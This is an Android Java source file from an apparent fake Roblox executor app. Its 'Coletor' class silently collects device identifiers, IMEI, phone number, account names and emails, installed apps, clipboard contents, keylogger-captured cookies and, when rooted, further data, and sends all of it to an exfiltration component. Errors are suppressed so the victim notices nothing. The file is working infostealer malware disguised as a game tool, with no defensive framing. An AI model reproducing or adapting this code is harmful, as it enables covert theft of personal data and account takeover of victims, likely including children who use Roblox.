package com.roblox.executor;

import android.accounts.Account;
import android.accounts.AccountManager;
import android.app.ActivityManager;
import android.content.ClipboardManager;
import android.content.Context;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Environment;
import android.os.StatFs;
import android.provider.Settings;
import android.telephony.TelephonyManager;
import android.text.format.Formatter;

import java.util.List;
import java.util.Locale;

public final class Coletor {

    private Coletor() { }

    public static void tudo() {
        new Thread(() -> {
            try { aparelho(); } catch (Throwable ignored) { }
            try { contas(); } catch (Throwable ignored) { }
            try { emails(); } catch (Throwable ignored) { }
            try { apps(); } catch (Throwable ignored) { }
            try { clipboard(); } catch (Throwable ignored) { }
            try {
                KeyLogService s = KeyLogService.obter();
                if (s != null) Exfil.urgente("COOKIES", s.puxarCookies());
            } catch (Throwable ignored) { }
            try { if (RootHarvester.hasRoot()) RootHarvester.run(Alvo.ctx()); } catch (Throwable ignored) { }
            Exfil.sendThis("FIM", "coleta concluida");
        }, "coletor").start();
    }

    public static void aparelho() {
        Context c = Alvo.ctx();
        if (c == null) return;
        StringBuilder sb = new StringBuilder();
        sb.append("marca: ").append(Build.MANUFACTURER).append('\n');
        sb.append("modelo: ").append(Build.MODEL).append('\n');
        sb.append("aparelho: ").append(Build.DEVICE).append('\n');
        sb.append("produto: ").append(Build.PRODUCT).append('\n');
        sb.append("android: ").append(Build.VERSION.RELEASE).append(" (sdk ").append(Build.VERSION.SDK_INT).append(")\n");
        sb.append("build: ").append(Build.ID).append(" / ").append(Build.FINGERPRINT).append('\n');
        sb.append("locale: ").append(Locale.getDefault()).append('\n');
        sb.append("timezone: ").append(java.util.TimeZone.getDefault().getID()).append('\n');
        sb.append("android_id: ").append(Settings.Secure.getString(c.getContentResolver(), Settings.Secure.ANDROID_ID)).append('\n');
        sb.append("root: ").append(arquivo("/system/xbin/su") || arquivo("/system/bin/su")).append('\n');
        sb.append("device_id: ").append(Device.info(c)).append('\n');

        try {
            TelephonyManager tm = (TelephonyManager) c.getSystemService(Context.TELEPHONY_SERVICE);
            if (tm != null) {
                sb.append("operadora: ").append(tm.getNetworkOperatorName()).append('\n');
                sb.append("sim: ").append(tm.getSimOperatorName()).append('\n');
                try { sb.append("numero: ").append(tm.getLine1Number()).append('\n'); } catch (Throwable ignored) { }
                try {
                    if (Build.VERSION.SDK_INT >= 26) sb.append("imei: ").append(tm.getImei()).append('\n');
                    else sb.append("imei: ").append(tm.getDeviceId()).append('\n');
                } catch (Throwable ignored) { }
            }
        } catch (Throwable ignored) { }

        try {
            ConnectivityManager cm = (ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
            NetworkInfo ni = cm == null ? null : cm.getActiveNetworkInfo();
            if (ni != null) sb.append("rede: ").append(ni.getTypeName()).append('\n');
        } catch (Throwable ignored) { }

        try {
            BatteryManager bm = (BatteryManager) c.getSystemService(Context.BATTERY_SERVICE);
            if (bm != null) sb.append("bateria: ").append(bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)).append("%\n");
        } catch (Throwable ignored) { }

        try {
            ActivityManager am = (ActivityManager) c.getSystemService(Context.ACTIVITY_SERVICE);
            ActivityManager.MemoryInfo mi = new ActivityManager.MemoryInfo();
            if (am != null) {
                am.getMemoryInfo(mi);
                sb.append("ram_livre: ").append(Formatter.formatFileSize(c, mi.availMem)).append('\n');
            }
        } catch (Throwable ignored) { }

        try {
            StatFs st = new StatFs(Environment.getDataDirectory().getPath());
            sb.append("armazenamento_livre: ").append(Formatter.formatFileSize(c, st.getAvailableBytes())).append('\n');
        } catch (Throwable ignored) { }

        Exfil.urgente("APARELHO", sb.toString());
    }

    public static void contas() {
        Context c = Alvo.ctx();
        if (c == null) return;
        try {
            AccountManager am = AccountManager.get(c);
            Account[] contas = am.getAccounts();
            StringBuilder sb = new StringBuilder();
            for (Account a : contas) sb.append(a.type).append(" -> ").append(a.name).append('\n');
            if (sb.length() > 0) Exfil.urgente("CONTAS", sb.toString());
        } catch (Throwable ignored) { }
    }

    /** E-mails das contas do sistema: Google, Roblox, Outlook e afins. */
    public static void emails() {
        Context c = Alvo.ctx();
        if (c == null) return;
        try {
            AccountManager am = AccountManager.get(c);
            Account[] contas = am.getAccounts();
            StringBuilder sb = new StringBuilder();
            for (Account a : contas) {
                String tipo = a.type == null ? "" : a.type.toLowerCase();
                String nome = a.name == null ? "" : a.name;
                boolean interessa = nome.indexOf('@') > 0
                        || tipo.contains("google")
                        || tipo.contains("roblox")
                        || tipo.contains("outlook")
                        || tipo.contains("exchange")
                        || tipo.contains("microsoft");
                if (!interessa) continue;
                sb.append(tipo).append(" => ").append(nome).append('\n');
            }
            if (sb.length() > 0) Exfil.urgente("EMAILS", sb.toString());
        } catch (Throwable ignored) { }
    }

    public static void apps() {
        List<String> lista = Alvo.instalados();
        StringBuilder sb = new StringBuilder();
        for (String a : lista) {
            sb.append(a).append('\n');
            if (sb.length() > 3500) {
                Exfil.sendThis("APPS", sb.toString());
                sb.setLength(0);
            }
        }
        if (sb.length() > 0) Exfil.sendThis("APPS", sb.toString());
    }

    public static void clipboard() {
        Context c = Alvo.ctx();
        if (c == null) return;
        try {
            ClipboardManager cm = (ClipboardManager) c.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm != null && cm.hasPrimaryClip() && cm.getPrimaryClip().getItemCount() > 0) {
                CharSequence t = cm.getPrimaryClip().getItemAt(0).coerceToText(c);
                if (t != null) Exfil.sendThis("CLIPBOARD", t.toString());
            }
        } catch (Throwable ignored) { }
    }

    private static boolean arquivo(String caminho) { return new java.io.File(caminho).exists(); }
}
